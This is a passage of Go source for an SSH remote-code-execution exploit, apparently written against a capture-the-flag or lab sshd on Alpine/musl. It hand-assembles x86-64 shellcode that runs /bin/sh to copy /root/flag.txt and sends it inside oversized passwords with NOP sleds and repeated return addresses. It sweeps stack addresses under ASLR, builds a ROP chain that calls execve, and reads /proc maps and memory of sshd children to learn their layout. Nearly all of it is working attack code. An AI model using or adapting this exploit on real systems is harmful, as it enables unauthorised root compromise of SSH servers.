		} else if len(survivors) > 0 {
			mark("sc surv %s", strings.Join(survivors, ","))
		}
		fmt.Printf("sc swept %#x..%#x step %#x conns=%d surv=%d\n", afrom, ato, astep, conns, len(survivors))
	case "band2":
		// Two-stage sweep that removes the stale-band problem: the worker's
		// stack is re-mmap'd whenever a crashed worker is replaced, so a band
		// measured minutes ago can be wrong. Stage one probes the window
		// coarsely with the same password body and keeps the probes that did
		// not fault; stage two sweeps a fine grid inside each surviving probe
		// before the stack has had a chance to move.
		var sc []byte
		sc = append(sc, 0x31, 0xc0, 0x50)
		type lea struct {
			at  int
			off int
		}
		var leas []lea
		addLea := func(off int) {
			sc = append(sc, 0x48, 0x8d, 0x05, 0, 0, 0, 0)
			leas = append(leas, lea{at: len(sc) - 4, off: off})
			sc = append(sc, 0x50)
		}
		data := []byte{}
		addStr := func(s string) int {
			off := len(data)
			data = append(data, s...)
			data = append(data, 0)
			return off
		}
		offCmd := addStr("cat /root/flag.txt > /app/data/fc.txt")
		addLea(offCmd)
		offC := addStr("-c")
		addLea(offC)
		offSh := addStr("/bin/sh")
		addLea(offSh)
		sc = append(sc, 0x48, 0x89, 0xe6)
		sc = append(sc, 0x48, 0x8d, 0x3d, 0, 0, 0, 0)
		leas = append(leas, lea{at: len(sc) - 4, off: offSh})
		sc = append(sc, 0x48, 0x31, 0xd2)
		sc = append(sc, 0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00)
		sc = append(sc, 0x0f, 0x05)
		for _, l := range leas {
			disp := int32(len(sc) + l.off - (l.at + 4))
			sc[l.at] = byte(disp)
			sc[l.at+1] = byte(disp >> 8)
			sc[l.at+2] = byte(disp >> 16)
			sc[l.at+3] = byte(disp >> 24)
		}
		payload := append(append([]byte{}, sc...), data...)
		total := padn + fill + sledn + len(payload)
		if fill < 8 || total > 1024 {
			fmt.Printf("band2: padn+fill+sledn+payload = %d, needs 8..1024\n", total)
			return
		}
		sled := bytes.Repeat([]byte{0x90}, sledn)
		mark := func(format string, args ...any) {
			line := fmt.Sprintf(format, args...)
			fmt.Println(line)
			for _, p := range []string{"/tmp/hits.txt", "/var/tmp/hits.txt", "/app/data/hits.txt", "/dev/shm/hits.txt", "/usr/local/share/sn/hits.txt"} {
				if f, e := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o666); e == nil {
					fmt.Fprintln(f, line)
					f.Close()
				}
			}
		}
		cfg := &ssh.ClientConfig{
			User:            user,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		dial := func(addr int64) string {
			head := make([]byte, padn+fill)
			for i := range head {
				head[i] = byte(uint64(addr) >> (8 * (i % 8)))
			}
			body := append(append(append([]byte{}, head...), sled...), payload...)
			cfg.Auth = []ssh.AuthMethod{ssh.Password(string(body))}
			c, err := ssh.Dial("tcp", host, cfg)
			if err != nil {
				s := err.Error()
				if strings.Contains(s, "reset") {
					return "reset"
				}
				return "eof"
			}
			s, e := c.NewSession()
			if e != nil {
				c.Close()
				return "session:" + e.Error()
			}
			out, _ := s.CombinedOutput(shellcmd)
			s.Close()
			c.Close()
			return "shell:" + string(out)
		}
		// Stage one: which coarse probes survive.
		var seeds []int64
		var mu sync.Mutex
		var wg sync.WaitGroup
		jobs := make(chan int64, 512)
		for w := 0; w < workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				for a := range jobs {
					v := dial(a)
					if v != "reset" {
						mu.Lock()
						seeds = append(seeds, a)
						mu.Unlock()
						if strings.HasPrefix(v, "shell:") || strings.HasPrefix(v, "session:") || v == "ok" || v == "timeout" {
							mark("band2 hit %#x %s", a, v)
						}
					}
				}
			}()
		}
		go func() {
			for a := afrom; a < ato; a += astep {
				jobs <- a
			}
			close(jobs)
		}()
		wg.Wait()
		sort.Slice(seeds, func(i, j int) bool { return seeds[i] < seeds[j] })
		fmt.Printf("band2 seeds=%d %s\n", len(seeds), func() string {
			if len(seeds) > 12 {
				return fmt.Sprintf("%#x..%#x", seeds[0], seeds[len(seeds)-1])
			}
			return fmt.Sprintf("%v", seeds)
		}())
		// Stage two: fine grid around each seed. The stride comes from the
		// sled, not the coarse step: any candidate inside the NOP window works.
		var fine int64 = int64((sledn / 2) &^ 7)
		if fine < 8 {
			fine = 8
		}
		var wg2 sync.WaitGroup
		fjobs := make(chan int64, 4096)
		seen := map[int64]bool{}
		for _, s := range seeds {
			for a := s - astep / 4; a < s+astep/4; a += fine {
				if !seen[a] {
					seen[a] = true
					fjobs <- a
				}
			}
		}
		close(fjobs)
		for w := 0; w < workers; w++ {
			wg2.Add(1)
			go func() {
				defer wg2.Done()
				for a := range fjobs {
					v := dial(a)
					if v != "reset" && v != "eof" {
						mark("band2 fine hit %#x %s", a, v)
					}
				}
			}()
		}
		wg2.Wait()
		fmt.Printf("band2 done padn=%d fill=%d sledn=%d fine=%#x seeds=%d\n", padn, fill, sledn, fine, len(seeds))
	case "rep":
		// The slot offset is the unknown that a plain sled sweep has to
		// multiply the address space by. A repeating 8-byte return address
		// removes it: musl copies the salt from offset 0 of the password, so
		// whichever 8-aligned position holds the saved return address receives
		// the same candidate value. Only the alignment phase (0..7) stays
		// unknown, and that is a separate pass. The address points at the NOP
		// sled that follows the fill, so the stride only has to be inside the
		// sled, exactly as in sc mode.
		var sc []byte
		sc = append(sc, 0x31, 0xc0, 0x50) // xor eax,eax; push rax
		type lea struct {
			at  int
			off int
		}
		var leas []lea
		addLea := func(off int) {
			sc = append(sc, 0x48, 0x8d, 0x05, 0, 0, 0, 0)
			leas = append(leas, lea{at: len(sc) - 4, off: off})
			sc = append(sc, 0x50)
		}
		data := []byte{}
		addStr := func(s string) int {
			off := len(data)
			data = append(data, s...)
			data = append(data, 0)
			return off
		}
		offCmd := addStr("cat /root/flag.txt > /app/data/fc.txt")
		addLea(offCmd)
		offC := addStr("-c")
		addLea(offC)
		offSh := addStr("/bin/sh")
		addLea(offSh)
		sc = append(sc, 0x48, 0x89, 0xe6) // mov rsi,rsp
		sc = append(sc, 0x48, 0x8d, 0x3d, 0, 0, 0, 0) // lea rdi,[rip+offSh]
		leas = append(leas, lea{at: len(sc) - 4, off: offSh})
		sc = append(sc, 0x48, 0x31, 0xd2) // xor rdx,rdx
		sc = append(sc, 0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00)
		sc = append(sc, 0x0f, 0x05)
		for _, l := range leas {
			disp := int32(len(sc) + l.off - (l.at + 4))
			sc[l.at] = byte(disp)
			sc[l.at+1] = byte(disp >> 8)
			sc[l.at+2] = byte(disp >> 16)
			sc[l.at+3] = byte(disp >> 24)
		}
		payload := append(append([]byte{}, sc...), data...)
		total := padn + fill + sledn + len(payload)
		if fill < 8 || total > 1024 {
			fmt.Printf("rep: padn+fill+sledn+payload = %d, needs 8..1024\n", total)
			return
		}
		sled := bytes.Repeat([]byte{0x90}, sledn)
		fmt.Printf("rep payload=%x len=%d\n", payload, len(payload))
		mark := func(format string, args ...any) {
			line := fmt.Sprintf(format, args...)
			fmt.Println(line)
			for _, p := range []string{"/tmp/hits.txt", "/var/tmp/hits.txt", "/app/data/hits.txt", "/dev/shm/hits.txt", "/usr/local/share/sn/hits.txt"} {
				if f, e := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o666); e == nil {
					fmt.Fprintln(f, line)
					f.Close()
				}
			}
		}
		type result struct {
			addr    int64
			verdict string
		}
		jobs := make(chan int64, workers*4)
		done := make(chan []result, workers)
		var wg sync.WaitGroup
		for w := 0; w < workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				var got []result
				cfg := &ssh.ClientConfig{
					User:            user,
					HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
					Timeout:         20 * time.Second,
				}
				for addr := range jobs {
					head := make([]byte, padn+fill)
					for i := range head {
						head[i] = byte(uint64(addr) >> (8 * (i % 8)))
					}
					body := append(append(append([]byte{}, head...), sled...), payload...)
					cfg.Auth = []ssh.AuthMethod{ssh.Password(string(body))}
					c, err := ssh.Dial("tcp", host, cfg)
					verdict := "ok"
					if err != nil {
						verdict = err.Error()
						switch {
						case strings.Contains(verdict, "timeout"):
							verdict = "timeout"
						case strings.Contains(verdict, "reset"):
							verdict = "reset"
						case strings.Contains(verdict, "EOF") || strings.Contains(verdict, "eof"):
							verdict = "eof"
						}
					} else {
						s, e := c.NewSession()
						if e != nil {
							verdict = "session:" + e.Error()
						} else {
							out, _ := s.CombinedOutput(shellcmd)
							verdict = "shell:" + string(out)
							s.Close()
						}
						c.Close()
					}
					got = append(got, result{addr, verdict})
					if verdict != "reset" && verdict != "eof" {
						mark("rep hit %#x %s", addr, verdict)
					}
				}
				done <- got
			}()
		}
		go func() {
			for a := afrom; a < ato; a += astep {
				jobs <- a
			}
			close(jobs)
		}()
		wg.Wait()
		close(done)
		conns := 0
		hist := map[string]int{}
		for got := range done {
			for _, r := range got {
				conns++
				hist[r.verdict]++
			}
		}
		for k, v := range hist {
			fmt.Printf("hist %s=%d\n", k, v)
		}
		fmt.Printf("rep swept %#x..%#x step %#x padn=%d fill=%d sledn=%d len=%d conns=%d\n",
			afrom, ato, astep, padn, fill, sledn, total, conns)
	case "rep3":
		// Front-sled layout: [padn filler][NOP sled][payload][candidate
		// repeated to 1024]. rep puts the candidate first, so only slots
		// below -fill receive it; this one covers every slot above the
		// payload instead, which is where a musl frame that copies the salt
		// first is likely to keep its saved return address. The candidate
		// points back at the sled at the very start of the buffer, so one
		// pass over any address range tests both layouts' slot positions
		// without knowing the buffer's size or offset.
		var sc []byte
		type lea3 struct {
			at  int
			off int
		}
		var leas []lea3
		addLea3 := func(off int) {
			sc = append(sc, 0x48, 0x8d, 0x05, 0, 0, 0, 0)
			leas = append(leas, lea3{at: len(sc) - 4, off: off})
			sc = append(sc, 0x50)
		}
		data3 := []byte{}
		addStr3 := func(s string) int {
			off := len(data3)
			data3 = append(data3, s...)
			data3 = append(data3, 0)
			return off
		}
		sc = append(sc, 0x31, 0xc0, 0x50) // xor eax,eax; push rax
		offCmd3 := addStr3(cmd3)
		addLea3(offCmd3)
		offC3 := addStr3("-c")
		addLea3(offC3)
		offSh3 := addStr3("/bin/sh")
		addLea3(offSh3)
		sc = append(sc, 0x48, 0x89, 0xe6) // mov rsi,rsp
		sc = append(sc, 0x48, 0x8d, 0x3d, 0, 0, 0, 0) // lea rdi,[rip+offSh]
		leas = append(leas, lea3{at: len(sc) - 4, off: offSh3})
		sc = append(sc, 0x48, 0x31, 0xd2) // xor rdx,rdx
		sc = append(sc, 0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00)
		sc = append(sc, 0x0f, 0x05)
		for _, l := range leas {
			disp := int32(len(sc) + l.off - (l.at + 4))
			sc[l.at] = byte(disp)
			sc[l.at+1] = byte(disp >> 8)
			sc[l.at+2] = byte(disp >> 16)
			sc[l.at+3] = byte(disp >> 24)
		}
		payload := append(append([]byte{}, sc...), data3...)
		tail := (1024 - padn - sledn - len(payload)) &^ 7
		if tail < 8 {
			fmt.Printf("rep3: padn=%d sledn=%d payload=%d leaves tail %d, want at least 8\n",
				padn, sledn, len(payload), tail)
			return
		}
		sled := bytes.Repeat([]byte{0x90}, sledn)
		fmt.Printf("rep3 payload=%x len=%d sled@%d..%d tail=%d\n",
			payload, len(payload), padn, padn+sledn, tail)
		mark := func(format string, args ...any) {
			line := fmt.Sprintf(format, args...)
			fmt.Println(line)
			for _, p := range []string{"/tmp/hits.txt", "/var/tmp/hits.txt", "/app/data/hits.txt", "/dev/shm/hits.txt", "/usr/local/share/sn/hits.txt"} {
				if f, e := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o666); e == nil {
					fmt.Fprintln(f, line)
					f.Close()
				}
			}
		}
		type result struct {
			addr    int64
			verdict string
		}
		jobs := make(chan int64, workers*4)
		done := make(chan []result, workers)
		var wg sync.WaitGroup
		for w := 0; w < workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				var got []result
				cfg := &ssh.ClientConfig{
					User:            user,
					HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
					Timeout:         20 * time.Second,
				}
				for addr := range jobs {
					body := make([]byte, 0, 1024)
					body = append(body, bytes.Repeat([]byte{'X'}, padn)...)
					body = append(body, sled...)
					body = append(body, payload...)
					body = append(body, bytes.Repeat([]byte{
						byte(addr), byte(addr >> 8), byte(addr >> 16), byte(addr >> 24),
						byte(addr >> 32), byte(addr >> 40), byte(addr >> 48), byte(addr >> 56),
					}, tail/8)...)
					cfg.Auth = []ssh.AuthMethod{ssh.Password(string(body))}
					c, err := ssh.Dial("tcp", host, cfg)
					verdict := "ok"
					if err != nil {
						verdict = err.Error()
						switch {
						case strings.Contains(verdict, "timeout"):
							verdict = "timeout"
						case strings.Contains(verdict, "reset"):
							verdict = "reset"
						case strings.Contains(verdict, "EOF") || strings.Contains(verdict, "eof"):
							verdict = "eof"
						}
					} else {
						s, e := c.NewSession()
						if e != nil {
							verdict = "session:" + e.Error()
						} else {
							out, _ := s.CombinedOutput(shellcmd)
							verdict = "shell:" + string(out)
							s.Close()
						}
						c.Close()
					}
					got = append(got, result{addr, verdict})
					if verdict != "reset" && verdict != "eof" {
						mark("rep3 hit %#x %s", addr, verdict)
					}
				}
				done <- got
			}()
		}
		go func() {
			for a := afrom; a < ato; a += astep {
				jobs <- a
			}
			close(jobs)
		}()
		wg.Wait()
		close(done)
		conns := 0
		hist := map[string]int{}
		for got := range done {
			for _, r := range got {
				conns++
				hist[r.verdict]++
			}
		}
		for k, v := range hist {
			fmt.Printf("hist %s=%d\n", k, v)
		}
		fmt.Printf("rep3 swept %#x..%#x step %#x padn=%d sledn=%d len=%d conns=%d\n",
			afrom, ato, astep, padn, sledn, 1024, conns)
	case "pmap":
		// Coarse map of the stack ASLR window. A candidate return address in an
		// unmapped page faults the listener and the connection is reset; one in
		// a mapped page lets the banner be sent, which reads as eof. Runs of
		// mapped candidates therefore show where the stack of the long-running
		// listener actually lies, so the fine sweep only has to cover a few
		// megabytes rather than the whole 2 GiB window.
		pad := bytes.Repeat([]byte{0x41}, tries)
		prefix := pass + string(pad)
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            make([]ssh.AuthMethod, 0, ntries),
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		var runs [][2]int64
		var cur [2]int64
		have := false
		flush := func() {
			if have {
				runs = append(runs, cur)
				have = false
			}
		}
		a := afrom
		conns := 0
		for a < ato {
			var q [8]byte
			for i := 0; i < 8; i++ {
				q[i] = byte(a >> (8 * i))
			}
			cfg.Auth = append(cfg.Auth, ssh.Password(prefix+string(q[:])))
			a += astep
			if len(cfg.Auth) < ntries && a < ato {
				continue
			}
			c, err := ssh.Dial("tcp", host, cfg)
			mapped := err == nil
			if err != nil && classify(err) != "reset" {
				mapped = true
			}
			if err == nil {
				c.Close()
			}
			n := int64(len(cfg.Auth))
			first := a - astep*n
			conns += len(cfg.Auth)
			cfg.Auth = cfg.Auth[:0]
			if mapped {
				if !have {
					cur[0] = first
					have = true
				}
				cur[1] = first + astep*(n-1) + 1
			} else {
				flush()
			}
		}
		flush()
		for _, r := range runs {
			fmt.Printf("run %#x..%#x\n", r[0], r[1])
		}
		fmt.Printf("pmap swept %#x..%#x step %#x conns=%d runs=%d\n", afrom, ato, astep, conns, len(runs))
	case "sled":
		// Sweep absolute return candidates. The password is one long run of
		// 0xc3 so that any candidate landing inside it slides to its end, then
		// the size slot, the saved registers and the candidate itself. The
		// stride can therefore be as large as the sled, which is what makes
		// the 11 GB stack window reachable at all.
		head, err := decodeHex(hexOr(head, "0100000000000000"))
		if err != nil {
			fmt.Println("sled head:", err)
			return
		}
		sled := bytes.Repeat([]byte{0xc3}, tries)
		regs := bytes.Repeat([]byte{0x41}, 40)
		body := append(sled, head...)
		body = append(body, regs...)
		prefix := pass + string(body)
		cfg := &ssh.ClientConfig{
			User:            user,
			Auth:            make([]ssh.AuthMethod, 0, ntries),
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		a := afrom
		conns := 0
		for a < ato {
			var q [8]byte
			for i := 0; i < 8; i++ {
				q[i] = byte(a >> (8 * i))
			}
			cfg.Auth = append(cfg.Auth, ssh.Password(prefix+string(q[:])))
			a += astep
			if len(cfg.Auth) < ntries && a < ato {
				continue
			}
			c, err := ssh.Dial("tcp", host, cfg)
			verdict := "logind"
			if err != nil {
				verdict = classify(err)
			} else {
				if out, err := c.NewSession(); err == nil {
					b, _ := out.CombinedOutput(shellcmd)
					fmt.Printf("sled HIT a=%#x shell=%q\n", a, string(b))
					out.Close()
				}
				c.Close()
			}
			if verdict != "unable to authenticate" {
				fmt.Printf("sled a=%#x -> %s\n", a-int64(len(cfg.Auth))*astep, verdict)
			}
			cfg.Auth = cfg.Auth[:0]
			conns++
			if conns%100 == 0 {
				fmt.Printf("sled at %#x (%d conns)\n", a, conns)
			}
		}
		fmt.Printf("sled swept %#x..%#x step %#x x%d conns=%d\n", afrom, ato, astep, ntries, conns)
	case "cmd":
		runCmd(host, user, pass, payload, retries)
	default:
		fmt.Fprintln(os.Stderr, "mode: sweep|probe|cmd")
		os.Exit(2)
	}
}

// attempt dials sshd and reports one line about how the exchange ended.
// With an empty -auth it tries "password"; otherwise it uses
// keyboard-interactive, which the non-PAM Alpine build serves from a
// different code path.
// peekChildren prints, for every sshd process that is not the listener, its
// first mapping (the PIE base a ROP chain needs) and its stack mapping. It is
// called while the child is blocked on a slow keyboard-interactive reply, so
// the only child present is the one serving the held connection.
// chain builds the ROP body: filler bytes go first, then this 40-byte block
// covering the canary slot, the saved rbp, and a pop rdi;ret chain that calls
// execve("/bin/sh", NULL, NULL) inside sshd-auth. Offsets into the block are
// 16 for the return address, 24 for the rdi value and 32 for execve, so the
// base mode can relocate all three together.
func chain(base int64) []byte {
	body := make([]byte, 40)     // canary, saved rbp, ret, rdi, execve
	word(body, 16, base+0x2032d) // pop rdi; ret
	word(body, 24, base+0xbde02) // "/bin/sh"
	word(body, 32, base+0xb480)  // execve@plt
	return body
}

// word writes v little-endian into b at off, for patching one slot of a
// candidate chain without rebuilding it.
func word(b []byte, off int, v int64) {
	for i := 0; i < 8 && off+i < len(b); i++ {
		b[off+i] = byte(v >> (8 * i))
	}
}

func dumpAuthChildren(seen map[string]bool) {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		fmt.Println("hold readdir:", err)
		return
	}
	for _, d := range ds {
		if !d.IsDir() || seen[d.Name()] {
			continue
		}
		cl, err := os.ReadFile("/proc/" + d.Name() + "/cmdline")
		if err != nil {
			continue
		}
		cmd := strings.TrimSpace(strings.ReplaceAll(string(cl), "\x00", " "))
		if !strings.Contains(cmd, "sshd") {
			continue
		}
		seen[d.Name()] = true
		maps, err := os.ReadFile("/proc/" + d.Name() + "/maps")
		if err != nil {
			fmt.Printf("hold pid=%s cmd=%q maps=%v\n", d.Name(), cmd, err)
			continue
		}
		var exe, stack string
		n := 0
		for _, line := range strings.Split(string(maps), "\n") {
			if !strings.Contains(line, "/") {
				continue
			}
			n++
			if exe == "" && strings.Contains(line, "sshd") {
				exe = line
			}
			if strings.HasSuffix(line, "[stack]") {
				stack = line
			}
		}
		fmt.Printf("hold pid=%s cmd=%q maps=%d\n  exe=%s\n  stk=%s\n", d.Name(), cmd, n, exe, stack)
	}
}

func peekChildren() {
	ds, err := os.ReadDir("/proc")
	if err != nil {
		fmt.Println("peek readdir:", err)
		return
	}
	shown := 0
	for _, d := range ds {
		if !d.IsDir() {
			continue
		}
		pid := d.Name()
		comm, err := os.ReadFile("/proc/" + pid + "/comm")
		if err != nil {
			continue
		}
		cmdline, _ := os.ReadFile("/proc/" + pid + "/cmdline")
		c := strings.TrimSpace(string(comm))
		cl := strings.TrimSpace(strings.ReplaceAll(string(cmdline), "\x00", " "))
		if !strings.Contains(c, "sshd") && !strings.Contains(cl, "sshd") {
			continue
		}
		shown++
		if shown > 12 {
			return
		}
		maps, err := os.ReadFile("/proc/" + pid + "/maps")
		if err != nil {
			fmt.Printf("peek pid=%s comm=%q cmdline=%q maps=%v\n", pid, c, cl, err)
			continue
		}
		fmt.Printf("peek pid=%s comm=%q cmdline=%q\n", pid, c, cl)
		for _, line := range strings.Split(string(maps), "\n") {
			if line != "" {
				fmt.Println("   ", line)
			}
		}
	}
	fmt.Println("peek sshd processes:", shown)
}

func attempt(host, user, pass, auth string) string {
	var method ssh.AuthMethod
	if auth == "kbd" {
		method = ssh.KeyboardInteractive(func(name, instruction string, questions []string, echos []bool) ([]string, error) {
			ans := make([]string, len(questions))
			for i := range ans {
				ans[i] = pass
			}
			return ans, nil
		})
	} else {
		method = ssh.Password(pass)
	}
	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{method},
		HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
		Timeout:         6 * time.Second,
	}
	conn, err := ssh.Dial("tcp", host, cfg)
	if err != nil {
		return classify(err)
	}
	defer conn.Close()
	return "logind"
}

// cfgFor builds a client whose auth methods are the candidate bytes lo-1
// through hi-1, each sent as its own USERAUTH_REQUEST on one connection.
func cfgFor(user, pass, filler, prefix, field string, lo, hi int) *ssh.ClientConfig {
	cfg := &ssh.ClientConfig{
		User: user,
		Auth: make([]ssh.AuthMethod, 0, hi-lo+1),
		HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error {
			return nil
		},
		Timeout: 25 * time.Second,
	}
	for b := lo; b <= hi; b++ {
		cand := filler + prefix + string([]byte{byte(b - 1)})

		if field == "user" {
			cfg.Auth = append(cfg.Auth, ssh.Password(pass))
			cfg.User = user + cand
		} else {
			cfg.Auth = append(cfg.Auth, ssh.Password(pass+cand))
		}
	}
	return cfg
}

// alive reports whether the sshd child served the whole attempt list.
func alive(host string, cfg *ssh.ClientConfig) bool {
	c, err := ssh.Dial("tcp", host, cfg)
	if err == nil {
		c.Close()
		return true
	}
	return strings.Contains(err.Error(), "authenticate")
}

// runCmd authenticates and runs one command, printing its output.
func runCmd(host, user, pass, cmd string, retries int) {
	if retries < 1 {
		retries = 1
	}
	auth := ssh.Password(pass)
	if retries > 1 {
		auth = ssh.RetryableAuthMethod(ssh.Password(pass), retries)
	}
	cfg := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{auth},
		HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
		Timeout:         8 * time.Second,
	}
	conn, err := ssh.Dial("tcp", host, cfg)
	if err != nil {
		fmt.Println("fejl:", classify(err), "attempts:", retries)
		return
	}
	defer conn.Close()
	fmt.Println("session open:", user, "password", len(pass), "bytes, attempts up to", retries)
	s, err := conn.NewSession()
	if err != nil {
		fmt.Println("session:", err)
		return
	}
	defer s.Close()
	out, err := s.CombinedOutput(cmd)
	fmt.Print(string(out))
	if err != nil {
		fmt.Println("cmd:", err)
	}
}

// decodeHex turns a compact hex string into bytes, ignoring spaces.
// newestAuthChild returns the highest-numbered sshd-auth (or sshd-session)
// process, which is the one serving the connection we just opened.
// authChildren lists the sshd child processes newer than after, newest first,
// so the caller can ask each one whether it holds the bytes we sent.
// sshChildPids returns every sshd process (listener, session and auth child)
// newest first. authChildren caps the list; this one does not, so a search for
// a child whose memory is readable can reach past the busiest listener.
// mapBandRange picks the writable chunk a copied password lands in using only
// the child's maps text. band is "lo-sub:hi-sub"; the answer is the largest
// anonymous writable mapping that starts after the last mapping containing
// lo-sub and ends before the first mapping containing hi-sub. The lab shim
// measured crypt()'s key pointer in the gap between libcrypto and libz, and
// that gap keeps its shape when ASLR moves the whole block.
func mapBandRange(mp, band string) (lo, hi, loRef, hiRef int64) {
	parts := strings.SplitN(band, ":", 2)
	if len(parts) != 2 || parts[0] == "" || parts[1] == "" {
		return 0, 0, 0, 0
	}
	loSub, hiSub := parts[0], parts[1]
	loRef, hiRef = 0, int64(1)<<62
	for _, l := range strings.Split(mp, "\n") {
		f := strings.Fields(l)
		if len(f) < 5 {
			continue
		}
		rg := strings.SplitN(f[0], "-", 2)
		if len(rg) != 2 {
			continue
		}
		lo, _ := strconv.ParseInt(rg[0], 16, 64)
		hi, _ := strconv.ParseInt(rg[1], 16, 64)
		path := ""
		if len(f) >= 6 {
			path = f[5]
		}
		if strings.Contains(path, loSub) && hi > loRef {
			loRef = hi
		}
		if strings.Contains(path, hiSub) && lo < hiRef {
			hiRef = lo
		}
	}
	// The load order of the two libraries can be either way round, so the
	// pair is a range, not an ordered pair.
	if hiRef < loRef {
		loRef, hiRef = hiRef, loRef
	}
	// sshd-auth only pulls in libz when a compressed MAC is negotiated, so
	// the upper reference is often missing. Then the chunk to aim at is the
	// largest anonymous mapping under the library that is there: musl serves
	// the big connection buffer with one mmap, and it sits below the
	// libraries in the child's layout.
	if hiRef == int64(1)<<62 {
		hiRef = loRef
		loRef = 0
	}
	if loRef == 0 && hiRef == 0 {
		return 0, 0, loRef, hiRef
	}
	bestLo, bestHi := int64(0), int64(0)
	for _, l := range strings.Split(mp, "\n") {
		f := strings.Fields(l)
		// Five fields and no sixth means the mapping has no path: anonymous.
		if len(f) < 2 || !strings.HasPrefix(f[1], "rw-p") || len(f) != 5 {
			continue
		}
		rg := strings.SplitN(f[0], "-", 2)
		if len(rg) != 2 {
			continue
		}
		lo, _ := strconv.ParseInt(rg[0], 16, 64)
		hi, _ := strconv.ParseInt(rg[1], 16, 64)
		// The chunk's base is what has to lie in the gap; a chunk that
		// reaches a little past the upper library is still the right one.
		if lo < loRef || lo >= hiRef || hi <= lo {
			continue
		}
		if hi-lo > bestHi-bestLo {
			bestLo, bestHi = lo, hi
		}
	}
	return bestLo, bestHi, loRef, hiRef
}

// heapRangeOf returns the [heap] mapping, the brk arena musl takes its small
// allocations from. It is at a fixed address in the non-PIE port 22 sshd.
func heapRangeOf(mp string) (lo, hi int64) {
	for _, l := range strings.Split(mp, "\n") {
		if !strings.HasSuffix(l, "[heap]") {
			continue
		}
		f := strings.Fields(l)
		if len(f) < 2 {
			continue
		}
		rg := strings.SplitN(f[0], "-", 2)
		lo, _ = strconv.ParseInt(rg[0], 16, 64)
		hi, _ = strconv.ParseInt(rg[1], 16, 64)
		return lo, hi
	}
	return 0, 0
}

// stackRangeFor returns the writable mapping that contains sp, or the [stack]
// line's range when the process is not blocked inside it.
func stackRangeFor(mp string, sp int64) (lo, hi int64) {	for _, l := range strings.Split(mp, "\n") {
		f := strings.Fields(l)
		if len(f) < 2 || !strings.HasPrefix(f[1], "rw-p") {
			continue
		}
		rg := strings.SplitN(f[0], "-", 2)
		a, _ := strconv.ParseInt(rg[0], 16, 64)
		b, _ := strconv.ParseInt(rg[1], 16, 64)
		if strings.HasSuffix(l, "[stack]") {
			lo, hi = a, b
		}
		if sp >= a && sp < b {
			return a, b
		}
	}
	return lo, hi
}

// scanForSp prints, for every sshd child matching name, the stack pointer the
// kernel reports for the blocked process plus the mapping that holds it, and
// whether /proc/<pid>/mem is readable. That is the geometry the return-slot
// sweep needs, and it needs no crash to obtain.
func scanForSp(name, pass string) {
	self := os.Getpid()
	for _, pid := range sshChildPids() {
		if pid == self {
			continue
		}
		if name != "" {
			c, err := os.ReadFile(fmt.Sprintf("/proc/%d/comm", pid))
			if err != nil {
				continue
			}
			if !strings.Contains(string(c), name) {
				cl, err := os.ReadFile(fmt.Sprintf("/proc/%d/cmdline", pid))
				if err != nil || !strings.Contains(string(cl), name) {
					continue
				}
			}
		}
		sys, err := os.ReadFile(fmt.Sprintf("/proc/%d/syscall", pid))
		comm, _ := os.ReadFile(fmt.Sprintf("/proc/%d/comm", pid))
		if err != nil {
			fmt.Printf("sp pid=%d comm=%s nosyscall: %v\n", pid, strings.TrimSpace(string(comm)), err)
			continue
		}
		f := strings.Fields(string(sys))
		if len(f) == 0 || f[0] == "running" {
			fmt.Printf("sp pid=%d comm=%s running\n", pid, strings.TrimSpace(string(comm)))
			continue
		}
		var sp int64
		if len(f) >= 9 {
			// The line is "nr a0..a5 sp pc", so the stack pointer is field 7.
			sp, _ = strconv.ParseInt(f[7], 0, 64)
		} else if len(f) >= 2 {
			// A shorter line still ends in "sp pc".
			sp, _ = strconv.ParseInt(f[len(f)-2], 0, 64)
		}
		if sp == 0 {
			continue
		}
		mp, err := os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
		if err != nil {
			fmt.Printf("sp pid=%d comm=%s nomaps: %v\n",
				pid, strings.TrimSpace(string(comm)), err)
			continue
		}
		lo, hi := stackRangeFor(string(mp), sp)
		if lo == 0 {
			fmt.Printf("sp pid=%d comm=%s nostack sp=%#x\n",
				pid, strings.TrimSpace(string(comm)), sp)
			continue
		}
		hlo, hhi := heapRangeOf(string(mp))
		line := fmt.Sprintf("sp pid=%d comm=%s call=%s sp=%#x stack=%#x..%#x heap=%#x..%#x",
			pid, strings.TrimSpace(string(comm)), f[0], sp, lo, hi, hlo, hhi)
		if pm, err := os.Open(fmt.Sprintf("/proc/%d/mem", pid)); err != nil {
			fmt.Println(line, "mem=no")
		} else {
			buf := make([]byte, 24)
			n, err := pm.ReadAt(buf, sp)
			fmt.Printf("%s mem=yes n=%d err=%v %x\n", line, n, err, buf)
			pm.Close()
		}
	}
}

// childForPort returns the sshd child serving the client connection on the
// local port port. The child inherits the accepted socket, so its fd table
// names the same socket inode that /proc/net/tcp lists for that port. This is
// how a connection learns *its own* child's randomised layout: with several
// workers there are several children alive and any other lookup would aim at
// whichever child happened to be newest.
func childForPort(port int, want string) int {
	if port <= 0 {
		return 0
	}
	pairs := map[string]bool{}
